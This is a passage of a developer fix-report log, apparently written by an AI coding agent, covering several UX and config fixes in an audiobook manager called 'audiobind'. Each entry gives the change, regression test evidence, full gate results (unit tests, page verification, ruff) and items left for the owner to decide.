FAIL: test_box_changed_while_saving_stays_unsaved_and_is_sent_next
FAIL: test_box_not_sent_but_edited_while_saving_is_not_marked_saved
FAIL: test_session_typed_while_saving_is_kept_for_the_next_save
Ran 8 tests in 0.262s
FAILED (failures=4)
```

After: new and neighbouring suites (`test_save_inflight_web10`, `test_settings_save_inflight`, `test_ui_a1`,
`test_wizard_step4`, `test_wizard_timeout`, `test_audit_p7_settings`) give `Ran 113 tests ... OK`.

### Gate (on `e5f4544`)

`python3 -m unittest discover -s tests -q`:

```
----------------------------------------------------------------------
Ran 4654 tests in 1069.539s

OK
```

`python3 docs/verify-page.py`:
- Port 8099 was held by another process (`OSError: [Errno 98] Address already in use`).
- I reran it in-process via runpy with `VERIFY_PORT=8131`. Nothing else changed.
- Result: 249 `ok` lines, 0 failure lines, and the last line is:

```
FAILURES: none
```

`ruff check .`:
- `ruff` is not on PATH. I ran ruff 0.17.4 through
  `briefs/tools/ruff_stats_s5.py --base=c4452dc`.
- HEAD and base are identical: no new findings and no `invalid-syntax`.

```
=== HEAD working tree      1048 E501   Found 1142 errors.
=== base c4452dc           1048 E501   Found 1142 errors.
```

(Full statistics, identical on both sides: 1048 E501, 26 I001, 20 F401, 16 B905, 15 UP031, 4 F541, 2 each of
UP032/B023/W292/UP037/F811/B007, 1 E741.)

`tests.matchbench` was not run, because no matching, tiering or unit-selection code changed.

### Left for the owner

- Not changed, and possibly worth a follow-up: in step 2 of the guide, `abWizardClientTest` writes
  `b.saved_url` (the address the server kept after its loopback retry) into the address box when the test
  returns.
  - If the address is edited during that test, the edit is replaced on screen.
  - Nothing is marked saved wrongly, because `abWizSave` posts every box each time with no `data-initial`.
  - It is outside this finding's "marked as saved / skipped on the next save" defect, so I left it.
- No browser was available here. The checks are the node harnesses above and `verify-page.py`, not a live
  click-through.

## 2026-12-17-ux-9 — MED — Setup completion overlooks unsuccessful connection tests

- **Target** `/opt/data/wt-wq-2026-12-17-ux-9`, branch `pass/wq-2026-12-17-ux-9`, base `cb0dc23`.
- **Source** review-2026-12-17-ux-b3ac05d.md. The brief cites `web.py` 9650-9701, but at base those lines are the
  step-4 preset box. The completion screen is `_wizard_done` (about 9831). The `watcher.py` 141-160 citation
  (`disabled_reason`) matches: it checks only that fields are filled in.
  - `_wizard_done` decided "ready" from four things: the tracker boxes are filled, the client address and sign-in
    are filled, the watch folder works, and the address verdict is not mismatch/home. When all four held it said
    "What happens now: Every N minutes, Audiobind searches your tracker".
  - It never looked at a test result. A rejected session cookie (401) or a client sign-in that failed still
    produced the finished screen.
- **Status** Fixed in commit `edd1e08`. FIXES.md is in a separate commit.

### Changes

- `audiobind/watcher.py`: a stored download-client test outcome, like the existing tracker session outcome.
  - `META_CLIENT_TEST` (`watcher_client_test`, value `{"at", "ok"}`), with `record_client_outcome` and
    `client_test_state` (`passed` / `failed` / `unknown`). Only the outcome and the time are stored: no setting
    value and no fingerprint of a password.
  - `CLIENT_CONNECTION_SETTINGS`, `client_effective_values`, and `client_settings_changed`. The last one forgets
    the outcome when the **effective** value of the client type, address or sign-in changes. This mirrors
    `tracker_settings_changed`.
  - `session_checked_at` returns when the stored session outcome was recorded.
- `audiobind/wizard.py` `test_client` (the guide's step-2 Test) records whether it signed in. It records after the
  loopback retry, so it describes the address that was actually saved.
- `audiobind/web.py`:
  - Settings > Watcher's **Test qBittorrent** (`/api/watcher/test-qbit`) records the outcome too. Its docstring
    says so.
  - `/api/settings` save and `reset_keys` take `client_effective_values()` before the write and call
    `client_settings_changed` after it.
  - `_wizard_done`. The tracker line keeps the saved-boxes sentence and adds what the stored session verdict says:
    - signed in: "your tracker answered a search (checked …)";
    - rejected: an ✗ line "Connection test failed: your tracker turned the session cookie away", linking to
      step 4 to test again;
    - unknown: a note "no search has succeeded with these settings yet", linking to step 4.

    The client line does the same from the stored client test: passed, failed (✗, linking to step 2), or "not
    run since these settings were saved" (a note, linking to step 2).
  - **What happens now** appears only when the configuration is complete **and** both tests passed. If it is
    complete but a test has not passed, the screen shows **Not confirmed yet**: "Everything is saved, but a
    connection test above has not passed, so searches or downloads may fail. Repeat the test from the link on
    its line." An incomplete configuration still gets the existing **Not fetching yet**.
  - Drawing the screen still sends nothing. It reads the stored outcomes only.
  - The Library card dismissal is unchanged: it is still set when the configuration is complete. The card is
    hidden whenever a tracker is configured anyway.
- `docs/acquisition.md`: the **Done** paragraph describes the connection-test lines, the links, **Not confirmed
  yet**, and that a client settings change forgets the old result.
- `tests/test_wizard_step4.py`, `TestTheEnd`. `complete()` now runs both tests passing: a fake qBittorrent for
  step 2 and a fake tracker for step 4. The old body is now `filled_in()`. Six new tests:
  - `test_the_lines_say_the_connection_tests_passed`
  - `test_a_rejected_session_is_not_done_and_links_to_the_test`: a 401 means no "What happens now", no "Every N
    minutes…", an ✗ line and the step-4 link.
  - `test_a_failed_client_test_is_not_done_and_links_to_the_test`: an auth failure means the step-2 link.
  - `test_untested_connections_are_named_with_their_steps`
  - `test_a_changed_sign_in_forgets_the_passed_client_test`: saving the same password keeps the result; a new
    password forgets it.
  - `test_the_settings_pages_client_test_counts_too`

### Regression evidence

I put the new tests on the pre-fix source with a temporary WIP commit of the source changes. Then
`git checkout HEAD~1 -- audiobind` and a run of the step-4 module, then `git checkout HEAD -- audiobind` and
`git reset --soft HEAD~1`:

```text
ERROR: test_a_changed_sign_in_forgets_the_passed_client_test
FAIL: test_a_failed_client_test_is_not_done_and_links_to_the_test
FAIL: test_a_rejected_session_is_not_done_and_links_to_the_test
FAIL: test_the_lines_say_the_connection_tests_passed
FAIL: test_untested_connections_are_named_with_their_steps
Ran 38 tests in 19.885s
FAILED (failures=4, errors=1)
```

`test_the_settings_pages_client_test_counts_too` passes before the fix: the old screen needed no test at all. It
guards the new record path.

With the fix, the guide modules:

```text
$ python3 -m unittest tests.test_wizard_step4 tests.test_wizard_step2 tests.test_wizard_step3 \
    tests.test_first_run_polish -q
Ran 121 tests in 46.333s
OK
```

### Gate (run on `edd1e08`)

```text
$ python3 -m unittest discover -s tests -q        # run_in_background
Ran 4640 tests in 1054.794s
OK

$ python3 docs/verify-page.py
OSError: [Errno 98] Address already in use        # 8099 held by another worktree; rerun on a free port
$ python3 -c "import os, runpy, sys; os.environ['VERIFY_PORT']='8193'; sys.argv=['docs/verify-page.py']; \
    runpy.run_path('docs/verify-page.py', run_name='__main__')"
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none

$ python3 -I /opt/data/briefs/tools/ruff_stats_s5.py --base=HEAD   # ruff 0.17.4; `ruff` is not on PATH
working tree: 1048 E501, 26 I001, 21 F401, 16 B905, 15 UP031, 4 F541, ... Found 1143 errors.  (no invalid-syntax)
base HEAD:    1048 E501, 26 I001, 21 F401, 16 B905, 15 UP031, 4 F541, ... Found 1143 errors.
```

Every ruff rule has the same count as the base, with zero invalid-syntax. The suite count is the ux-8 count (4634)
plus the 6 new tests.

`tests.matchbench` was not run because matching, tiering and unit selection are untouched.

### Needs decision

- **Does an untested connection block "done"?** "Unknown" covers two cases: never tested, and a test that failed
  without saying anything about the session (404 search path, 5xx, a non-JSON answer). The tracker client records
  those as "no evidence", so the two cannot be told apart. I chose the safe reading. Both count as **not
  confirmed**: a note line with a link to the test, and no "What happens now". The watcher itself is not gated: a
  configured watcher still runs whether or not a test passed. The screen's wording says "may fail", not "fetches
  nothing". The owner should decide whether the watcher should also wait for a passed test. I did not change
  that.
- **Client results from real cycles.** Only the two explicit tests record the client outcome. A cycle that fails to
  hand a torrent to the client does not change it. Recording cycle failures is a wider change to watcher
  behaviour, so I left it for the owner.

## 2026-12-17-ux-8 — MED — Re-download can queue a request that the operator cannot access

- **Target** `/opt/data/wt-wq-2026-12-17-ux-8`, branch `pass/wq-2026-12-17-ux-8`, base `a43f4cf`.
- **Source** review-2026-12-17-ux-b3ac05d.md. The brief cites `web.py` 11048-11055, but at base those lines are the
  `conv_error` block. The Re-download code is the `redownload_button` build in `render_detail` (about 11236) and the
  `action == "redownload"` branch of `/api/unit` (about 14206).
  - The button was enabled whenever the book had a valid ASIN, and the server queued a wishlist row on that test alone.
  - The Wishlist rail tab and the watcher are shown only when `watcher_mod.configured()` is true.
  - So a library-only install queued a job that nothing would ever fetch, and there was no Wishlist to manage it from.
- **Status** Fixed in commit `e337878`. FIXES.md is in a separate commit.

### Changes

- `audiobind/web.py`, book window: with no configured watcher (the same check that hides the Wishlist tab), Re-download
  is rendered **disabled** and its title names the prerequisite. A hint under the actions row reads "Re-download asks
  your tracker for a fresh copy, so it needs downloading set up first: Settings › Watcher" and links to
  `/settings?tab=watcher`. That tab is always rendered, so the link is never dead.
  - With a watcher configured, the button keeps its existing behaviour, including the existing no-ASIN disabled state.
- `audiobind/web.py`, `/api/unit` `redownload`: before any lookup or write, a request made without a configured
  watcher gets **409** and nothing is queued. The error reads: "…downloading is not set up, so nothing was queued.
  Set it up in Settings > Watcher, then try again. Your current copy is untouched." The response also carries
  `"settings": "/settings?tab=watcher"`.
  - This also covers a stale page and the older client path that sends the ASIN in the payload.
  - The existing JS shows `error` in a toast and re-enables the button.
- `docs/using.md`: the book-window section now describes Re-download: it deletes nothing, the job goes on the
  Wishlist, and it needs a configured watcher, with a link to Settings > Watcher.
- `tests/test_redownload_needs_watcher.py` (new, 5 tests). With no watcher:
  - the request is refused with the Settings pointer, no wishlist row is written and the book is unchanged;
  - the payload-ASIN path is refused too;
  - the window shows the disabled button and the hint links to `/settings?tab=watcher`.

  The other 2 tests are controls with a watcher: the button is live with no hint, and the request still queues.
- Existing tests that exercise a working Re-download now say they assume a watcher. Each test's `setUp` patches
  `web.watcher_mod.configured` to `True`, and the patch is undone in cleanup. Before this fix those tests were
  silently relying on a library-only install accepting the request. Affected classes:
  - `RedownloadTests` and `RedownloadButtonTests` in `tests/test_redownload.py`
  - `ReplacementCase` in `tests/test_audit_p3.py`
  - `RedownloadConfirmationTests` in `tests/test_audit_p1.py`
  - `DetailCase` in `tests/test_audit_p7_detail.py`

  The assertions are unchanged.

### Regression evidence

The new module, run against `audiobind/web.py` at HEAD (base). The file was swapped in and restored by `/tmp/ux8_before.py`:

```text
FAIL: test_a_request_carrying_its_own_asin_is_refused_too
FAIL: test_the_book_window_explains_the_prerequisite_and_links_to_settings
FAIL: test_the_request_is_refused_and_nothing_is_queued
Ran 5 tests in 2.596s
FAILED (failures=3)
restored: True
```

With the fix, the new module plus every module that touches re-download:

```text
$ python3 -m unittest tests.test_redownload_needs_watcher tests.test_redownload tests.test_audit_p3 \
    tests.test_audit_p1 tests.test_audit_p7_detail tests.test_redownload_not_queued tests.test_manual_outcome \
    tests.test_adopt_snatched tests.test_watcher_uncertain_handoff tests.test_advice_names_real_buttons
Ran 166 tests in 48.685s
OK
```

### Gate (run on `e337878`)

```text
$ python3 -m unittest discover -s tests -q      # via /tmp/ux8_gate.py suite (log /tmp/ux8_suite.log)
Ran 4634 tests in 1030.543s
OK

$ python3 docs/verify-page.py
OSError: [Errno 98] Address already in use      # 8099 held by another worktree; rerun on a free port via runpy
$ python3 /tmp/ux8_gate.py verify                # sets VERIFY_PORT in-process, then runs docs/verify-page.py
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none

$ python3 -I /opt/data/briefs/tools/ruff_stats_s5.py --base=HEAD   # ruff 0.17.4; `ruff` is not on PATH
working tree: 1048 E501, 26 I001, 21 F401, 16 B905, 15 UP031, 4 F541, ... Found 1143 errors.  (no invalid-syntax)
base HEAD:    1048 E501, 26 I001, 21 F401, 16 B905, 15 UP031, 4 F541, ... Found 1143 errors.
```

Every ruff rule has the same count as the base, with zero invalid-syntax. The suite count is the ux-7 count (4629)
plus the 5 new tests.

`tests.matchbench` was not run because matching, tiering and unit selection are untouched.

### Needs decision

- **What "set up" means.** The gate is `watcher_mod.configured()`, meaning every tracker setting is filled in. That is
  the same check that decides whether the Wishlist tab and the watcher bar appear, so a queued job always has a visible
  place to be managed. A watcher that is configured but **disabled** (for example, no qBittorrent address yet) or
  **paused** still accepts the request. The Wishlist's watcher bar already shows that state and links to Settings.
  The owner should decide whether Re-download should also refuse in those states. I did not guess.
- **The rest of the brief.** Nothing else in it is open.

## 2026-12-17-ux-7 — MED — Discover and Series actions become stuck after connection failures

- **Target** `/opt/data/wt-wq-2026-12-17-ux-7`, branch `pass/wq-2026-12-17-ux-7`, base `a3beb22`.
- **Source** review-2026-12-17-ux-b3ac05d.md (the brief cites `web.py` 2114; at base the declaration was at 2147).
  `const AB_DOWN` was declared only in the Library page script (`SCRIPT`). `SERIES_SCRIPT` (`abSeriesMark`,
  `abSeriesWant`, `abSeriesWantAll`) and `DISCOVER_SCRIPT` (`abWant`, the wishlist remove, `abRetry`, `abRequeue`
  and others) call `abToast(AB_DOWN)` in their `.catch`. Those pages load `nav` and their own asset, not `library`, so
  a dropped connection threw `ReferenceError: AB_DOWN is not defined` inside the handler. The button stayed disabled
  on "adding…" and no toast appeared.
- **Status** Fixed in commit `b160d2f`. FIXES.md is in a separate commit.

### Changes

- `audiobind/web.py`: the `AB_DOWN` declaration and its comment moved unchanged from `SCRIPT` into `NAV_SCRIPT`, which
  every page loads first (`<script src="{nav_src}">` comes before `{page_src}`). It is declared once. A second
  top-level `const` in a page script would be a redeclaration SyntaxError that kills the whole page script.
- `tests/test_redownload_not_queued.py`: the harness reads the AB_DOWN text from `web.NAV_SCRIPT` instead of
  `web.SCRIPT`. Without this, its fallback `'down'` would fail `test_an_unreachable_daemon_names_a_step_that_still_exists`.
- `tests/test_shared_down_message.py` (new, 4 tests):
  - It loads the served `nav` + `series` and `nav` + `discover` assets into a node `vm` with a `fetch` that rejects.
  - It calls `abSeriesWant`, `abSeriesWantAll`, `abSeriesMark`, `abWant`, `abRetry` and `abRequeue`.
  - For each one it asserts: no unhandled rejection, the toast starts "Could not reach the daemon.", and the button
    is enabled again with its label restored.
  - Static checks: AB_DOWN is declared once in `NAV_SCRIPT` and in no other JS asset, and every page whose asset uses
    it loads nav before the page script.

### Regression evidence

The new test, run on a `git archive HEAD` copy of the base with only the test file added (`/tmp/ux7_before.py`):

```text
test_discover_wishlist_actions ... FAIL
test_series_wishlist_actions ... FAIL
test_declared_in_nav_only ... FAIL
test_every_page_that_uses_it_loads_nav ... ok
AssertionError: Lists differ: ['AB_DOWN is not defined'] != []
Ran 4 tests in 0.046s
FAILED (failures=3)
```

With the fix:

```text
$ python3 -m unittest tests.test_shared_down_message tests.test_redownload_not_queued tests.test_error_remedies
Ran 13 tests in 0.663s
OK
```

### Gate (run on `b160d2f`)

```text
$ python3 -m unittest discover -s tests -q
Ran 4629 tests in 1001.436s
OK

$ python3 docs/verify-page.py
OSError: [Errno 98] Address already in use      # 8099 held by another worktree; rerun on a free port via runpy
$ python3 /tmp/ux7_verify.py                     # sets VERIFY_PORT in-process, then runs docs/verify-page.py
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none

$ python3 -I /opt/data/briefs/tools/ruff_stats_s5.py --base=HEAD   # ruff 0.17.4; `ruff` is not on PATH
working tree: 1048 E501 ... Found 1143 errors.   (no invalid-syntax)
base a3beb22: 1048 E501 ... Found 1143 errors.
```

Every ruff rule has the same count as the base. The moved `AB_DOWN` line is 111 characters, the same pre-existing
E501 in its new place. The two long lines in the new test were wrapped before the commit.

`tests.matchbench` was not run: matching, tiering and unit selection are untouched.

### Needs decision

Nothing for this finding. A side note: `SERIES_SCRIPT` and `DISCOVER_SCRIPT` each still define their own `abToast`
(5 s, with no long-text extension). The Library one is in `SCRIPT`. That is outside this finding and was left as it is.

## 2026-12-17-ux-14 — MED — Book-detail documentation directs operators to the wrong tab

- **Target** `/opt/data/wt-wq-2026-12-17-ux-14`, branch `pass/wq-2026-12-17-ux-14`, base `69f9cc3`.
- **Source** review-2026-12-17-ux-b3ac05d.md. At base, `docs/using.md` 73-75 listed only the **Overview**,
  **Files** and **History** tabs, and 490-491 said that a review-queue book's runtime comparison and Audible match
  are on the Overview tab, adding "Choose another edition or edit overrides there". `audiobind/web.py` renders four
  tabs (`tabs = (("overview", …), ("match", …), ("files", …), ("history", …))`, line 11294). The `match`
  panel holds the evidence, the runtime comparison, the ASIN row, the other editions with **Use this edition**,
  and the Metadata editor (`ab-edit`, built at 11108). A book in `review`/`held` opens on Match.
- **Status** Fixed in one commit: the doc, the test and this report. No code change was needed because the UI was
  right and the guide was wrong.

### Changes

- `docs/using.md`, book window paragraph: lists all four tabs with what each holds. **Match** is named as the place
  to decide the edition and set the Metadata overrides. It also says which tab a book opens on (Match for
  Review/Held, marked red; Overview otherwise).
- `docs/using.md`, review-queue paragraph: a waiting book opens on **Match** (match, runtime comparison, other
  editions), and edition and override changes are made there. A failed conversion's error is on **Overview**, where
  `conv_error` renders.
- `tests/test_book_tabs_doc.py` (new, 6 tests) renders a Review book window and reads its tab strip and panels.
  It asserts:
  - the guide names every rendered tab;
  - the edition, ASIN and override controls are in the Match panel and not in Overview;
  - the guide's Match item carries the edition and override guidance, and its Overview item does not mention editions;
  - the open-on-Match rule is documented;
  - the review-queue advice names Match before "Choose another edition".

### Regression evidence

The new tests, run against `docs/using.md` at base (file swapped in and restored by `/tmp/ux14_before.py`):

```text
FAIL: test_the_guide_names_the_tab_a_waiting_book_opens_on
FAIL: test_the_review_queue_advice_points_at_match
Ran 6 tests in 0.022s
FAILED (failures=6, errors=1)
restored: True
```

(The failure count includes subtests. The `names_every_rendered_tab` and `sends_edition_decisions_to_match`
tests also failed or errored at base.) With the fix:

```text
$ python3 -m unittest tests.test_book_tabs_doc -v
Ran 6 tests in 0.015s
OK
```

### Gate (run on the finding commit's tree)

```text
$ python3 -m unittest discover -s tests -q
Ran 4625 tests in 1010.191s
OK

$ python3 docs/verify-page.py
OSError: [Errno 98] Address already in use      # 8099 held by another worktree; rerun on 8214 via runpy
$ python3 -c "...os.environ['VERIFY_PORT'] = '8214'...runpy.run_path('docs/verify-page.py', run_name='__main__')"
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none

$ ruff check . --statistics   (via python3 -I /opt/data/briefs/tools/ruff_stats_s5.py --base=HEAD; ruff 0.17.4)
worktree (incl. new test): 1048 E501, 26 I001, 21 F401, 16 B905, 15 UP031, 4 F541, ... Found 1143 errors.
base HEAD 69f9cc3:         1048 E501, 26 I001, 21 F401, 16 B905, 15 UP031, 4 F541, ... Found 1143 errors.
invalid-syntax: 0 in both. No new findings.
```

`ruff` is not on PATH in this sandbox, so the runner script found the binary itself. The match bench was not run
because the change touches no matching, tiering or unit selection.

### Needs decision

None.

---

# FIXES — pass/wq-2026-12-17-ux-11

## 2026-12-17-ux-11 — MED — Download wishlist provides no completion or failure feedback

- **Target** `/opt/data/wt-wq-2026-12-17-ux-11`, branch `pass/wq-2026-12-17-ux-11`, base `e41165a`.
- **Source** review-2026-12-17-ux-b3ac05d.md. At this pass's base, `abCycle` accepted the watcher POST, showed
  a background-download toast and unconditionally reset the button eight seconds later.
- **Status** Fixed. The code and tests in `1238a7d` passed the gate below. This report is folded into the same
  finding commit. The report amendment changes only `FIXES.md`.

### Changes

- `audiobind/web.py` keeps Download wishlist busy while `/api/watcher` reports a running cycle. A failed status
  poll shows that status is unavailable and tries the read again. A page opened mid-cycle also follows its status.
  The completion feedback uses the stored cycle's search, handoff, miss, refusal, error, preview, and budget
  outcomes. The Wishlist refreshes its server-rendered rows, counts, notes, and actions, preserving the outcome
  toast and scroll position. It waits for open row editors, confirmations, or pending row actions before refreshing.
  The last cycle's result remains above the Wishlist.
- `audiobind/watcher.py` reserves the cycle before accepting the request so the first status poll can see that
  it is busy even before the worker runs. It records early skips and unexpected failures before releasing the
  reservation. Previously these could leave an unrelated previous cycle's summary on screen.
- `docs/acquisition.md` describes the feedback and refresh.

### Regression evidence

The new Node-based browser-script test checks a running cycle, a second busy poll, a tracker refusal, a deferred
refresh while editing, and preservation of the result through the refresh. The watcher tests check that an accepted
cycle is busy before its thread runs, that another cycle cannot obtain its reservation, and that early skips or
unexpected failures replace the previous result. Page and HTTP tests check the escaped persistent summary and
the real watcher status endpoint's counts after a mocked tracker search.

The three initial regression tests ran against the base before the fix:

```text
FAIL: test_button_waits_for_cycle_and_refreshes_wishlist_with_outcome
      AssertionError: False is not true (the button reset while the cycle was still running)
FAIL: test_accepted_cycle_is_busy_before_the_worker_runs
      AssertionError: False is not true
ERROR: test_manual_cycle_failure_replaces_previous_result
       KeyError: 'trigger'
Ran 3 tests in 0.067s
FAILED (failures=2, errors=1)
```

Focused checks with the implementation:

```text
$ python3 -m unittest tests.test_download_wishlist_button tests.test_watcher tests.test_watcher_web -q
----------------------------------------------------------------------
Ran 74 tests in 6.330s

OK

$ python3 -m unittest tests.test_download_wishlist_button -q
----------------------------------------------------------------------
Ran 10 tests in 0.147s

OK
```

The second focused run includes the final edit-refresh guard and test changes.

### Gate (code commit `1238a7d`, Python 3.14.9)

**1. Full unit suite.** The first run of `python3 -m unittest discover -s tests -q` on the final code commit
exited 139 (`Segmentation fault`), immediately after the API-credential tests. Earlier findings in this file
record an intermittent crash at the same point. Two earlier runs on superseded code commits were intentionally
interrupted when the refresh guard and test formatting were amended. The final code commit was therefore run
again with `PYTHONFAULTHANDLER=1 python3 -m unittest discover -s tests -q`, in a background process, exit 0.
The diagnostic run completed the entire suite:

```text
----------------------------------------------------------------------
Ran 4619 tests in 1004.335s

OK
```

Logs: `/tmp/ux11-gate-unittest.log` (native crash), `/tmp/ux11-gate-unittest-faulthandler.log` (successful run).

**2. Page verification.** The initial default-port attempt failed with `OSError: [Errno 98] Address already in use`.
The final run used `VERIFY_PORT=39203` with the script's throwaway state directory, exit 0, 249 `ok` checks.
Actual tail from `/tmp/ux11-gate-verify-page.log`:

```text
       /assets/wizard.419e347e7625e315.js  12898 bytes, 3503 gzip
  ok   asset wizard.419e347e7625e315.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

**3. Ruff.** `ruff check .` (0.17.4, invoked by full path)
exited 1 for the existing lint baseline. Actual `ruff check . --statistics` output:

```text
1048	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  21	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  15	UP031	[ ] printf-string-formatting
   4	F541 	[*] f-string-missing-placeholders
   2	UP032	[*] f-string
   2	B023 	[ ] function-uses-loop-variable
   2	W292 	[*] missing-newline-at-end-of-file
   2	UP037	[*] quoted-annotation
   2	F811 	[*] redefined-while-unused
   2	B007 	[ ] unused-loop-control-variable
   1	E741 	[ ] ambiguous-variable-name
Found 1143 errors.
[*] 59 fixable with `--fix` (22 unsafe fixes available with `--fix --unsafe-fixes`).
```

JSON diagnostics were compared against a temporary `git archive` of `e41165a` by file, rule, message and
source text for E501. The output of the comparison:

```text
Base diagnostics: 1144
Current diagnostics: 1143
Added: 0
Removed: 1
Current invalid-syntax: 0
```

The removed E501 was the existing watcher worker-construction line. The lint gate meets the baseline requirement.
Logs: `/tmp/ux11-gate-ruff.log`, `/tmp/ux11-gate-ruff-statistics.log`, `/tmp/ux11-gate-ruff-baseline.log`.

**4. Match bench.** Matching, tiering, and unit selection are unchanged. The match gate is inapplicable.

### Needs decision

None for this finding. The intermittent native test-run crash is recorded above, and the diagnostic full suite
passed. The fix and gate used local throwaway data and mocked tracker responses.

---

# FIXES — pass/wq-2026-12-17-ux-10

## 2026-12-17-ux-10 — MED — Library polling can permanently miss a completed state change

- **Target** `/opt/data/wt-wq-2026-12-17-ux-10`, branch `pass/wq-2026-12-17-ux-10`, base `11ef964`,
  fix commit `c63525e`.
- **Status** Fixed. The regression tests and the full gate passed. One point on the review's wording is
  under Needs decision; no owner action is needed for the fix itself.
- **Source** review-2026-12-17-ux-b3ac05d.md. The cited lines (2852-2860) are `abBusy()` at both
  `b3ac05d` and HEAD. The poll code is `abWatchState()`, line 3095 at base.
- **What HEAD actually did.** The review's literal evidence, "`lastCounts = sig` executes even when
  `abBusy()` prevents the reload", is **not** what HEAD does after the first poll. `lastCounts` is
  assigned only once, on the first answer. After that it never moves, so a change seen while a book
  window is open stays "moved" on every poll, and the page reloads as soon as the window closes. A node
  harness run of that exact scenario at base (converting, then done while busy, then the window closes)
  reloaded. The new test `test_a_conversion_that_ends_behind_the_book_window_reloads_when_it_closes`
  pins that behaviour and passes both before and after the fix.
  The real permanent miss is that one assignment: **the first poll adopts whatever the server says as the
  baseline, without comparing it to what the page was rendered from.** A change that lands between
  render and the first poll is recorded as "already observed", and the page keeps showing the old status
  until something else changes. That window is wide in practice. `abPollStart` does not poll while the
  tab is hidden, so a library tab opened in the background, or left hidden over a reload, takes its
  baseline only when it is next shown. It is also hit when the book window opens itself on load
  (`?book=`, `data-reopen`) and a conversion ends before the first poll.
- **Change** (the expected behaviour: keep the pending revision until the page has actually refreshed)
  - `audiobind/web.py` `render()`: reads `rev = _page_revision(state)` before the rows (the same order
    `render_series` uses, so a write during render errs towards a reload) and sends it as `AB_REV` in the
    `ab-data` JSON block. The value is the same string `/api/state` returns as `rev`.
  - `audiobind/web.py` `abWatchState()`: on the first answer, if `window.AB_REV` is set and `d.rev`
    differs from it, the page is behind. `lastCounts` becomes `''`, which never equals a signature, so
    every later poll counts the change as moved (and `tick()` stays `active`) until the page really
    reloads. A matching first answer is still the baseline, as before. Pages without `AB_REV` behave as
    before. No new global was added, so the existing harnesses that copy the function source still work.
- **Tests**
  - `tests/test_audit_p7_poll.py`, 4 new tests:
    `test_a_change_before_the_first_poll_is_not_swallowed_as_the_baseline` (page built at r1, first poll
    sees r2 while a book window is open: no reload while open, reload once closed, polls stay `active`),
    `test_a_first_poll_matching_the_page_is_the_baseline` (no spurious reload),
    `test_a_conversion_that_ends_behind_the_book_window_reloads_when_it_closes` (the review's scenario),
    and `test_the_library_page_carries_the_revision_it_was_built_from` (`AB_REV` equals
    `snapshot()["rev"]`).
  - The `TICK` harness here and the `HARNESS` in `tests/test_one_state_poll.py` gain `const window = {};`.
  - `tests/test_audit_p5_csp.py`: the pinned `ab-data` key list now includes `AB_REV`.

### Regression evidence

`python3 -m unittest tests.test_audit_p7_poll tests.test_one_state_poll` with HEAD's `audiobind/web.py`
put back temporarily and the new tests kept (script `/tmp/ux10/before_after.py`, which restores the
fixed file afterwards):

```text
=== BEFORE (HEAD web.py) ===
ERROR: test_the_library_page_carries_the_revision_it_was_built_from (tests.test_audit_p7_poll.TickTests...)
FAIL: test_a_change_before_the_first_poll_is_not_swallowed_as_the_baseline (tests.test_audit_p7_poll.TickTests...)
Ran 22 tests in 0.418s
FAILED (failures=1, errors=1)
=== AFTER (fixed web.py) ===
Ran 22 tests in 0.417s
OK
```

The book-window scenario test and the baseline test pass both before and after, as they should.

### Gate (commit `c63525e`)

`python3 -m unittest discover -s tests -q` (run through `/tmp/ux10/gate.py suite`, backgrounded):

```text
--- suite: exit 0 in 1021s
watcher test (session) failed: TrackerAuthError
.../tempfile.py:538: ResourceWarning: Implicitly cleaning up <HTTPError 404: 'Not Found'>
wishlist watcher: the tracker could not be reached (AssertionError); backing off 60s
----------------------------------------------------------------------
Ran 4615 tests in 1019.632s

OK
```

(4611 at the previous pass, plus the 4 new poll tests. The three stderr lines are log output from
existing watcher tests, not failures.)

`python3 docs/verify-page.py`. Port 8099 was held by another worktree (`OSError: [Errno 98] Address
already in use` on the first attempt), so it ran in-process via runpy on a free port
(`/tmp/ux10/verify.py`):

```text
  ok   asset wizard.419e347e7625e315.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

`ruff check . --statistics` (ruff 0.17.4 through `/opt/data/briefs/tools/ruff_stats_s5.py --base=HEAD~1`,
because `ruff` is not on PATH here). The worktree and the base `11ef964` are identical:

```text
1049	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  21	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  15	UP031	[ ] printf-string-formatting
   4	F541 	[*] f-string-missing-placeholders
  ...
Found 1144 errors.          (base 11ef964: Found 1144 errors.; invalid-syntax: 0 in both)
```

`python3 -m tests.matchbench` was not run. The change touches only the library page's status poll, not
matching, tiering or unit selection. No browser check was run: there is no browser in this sandbox. The
page script was exercised in node harnesses.

### Needs decision

- **The review's stated mechanism does not match HEAD.** HEAD never re-assigns `lastCounts` after the
  first poll, so the "busy window swallows the change" path the review describes did not reproduce. The
  fix targets the first-poll baseline, which is the place where an unseen change really is marked as
  observed. The review's own scenario is now pinned by a test. If the reviewer had a different
  reproduction in mind (for example a browser where the reload itself is refused), it should be filed
  with steps.
- **Side effect, by design.** A page whose first poll finds the server already moved on now reloads
  once on that first poll (when nothing is busy and no scan is running). Before, it reloaded only on
  the next change. In a library that changes every few seconds this adds no extra reloads, because each
  change already caused one.

# FIXES — pass/wq-2026-12-17-support-9

## 2026-12-17-support-9 — MED — Preflight accepts overlapping library and output directories

- **Target** `/opt/data/wt-wq-2026-12-17-support-9`, branch `pass/wq-2026-12-17-support-9`, base `b6e3c36`,
  fix commit `dcd9346`.
- **Status** Fixed. The regression tests and the full gate passed. Items left for the owner are under
  Needs decision.
- **Source** review-2026-12-17-support-b3ac05d.md. Confirmed at HEAD in `Config.preflight()`
  (`audiobind/config.py`, line 667 at base, not 651-654 as the brief says; the code matches):
  `if self.library_root.resolve() == self.output_root.resolve():` was the only overlap check. So
  `OUTPUT_ROOT=/library/converted` passed, and every scan of `LIBRARY_ROOT` could pick up published books
  as new sources.
- **Change**
  - `audiobind/config.py`: preflight resolves both roots once and keeps the equality check and its
    message. It then refuses `output.is_relative_to(library)` or `library.is_relative_to(output)` with
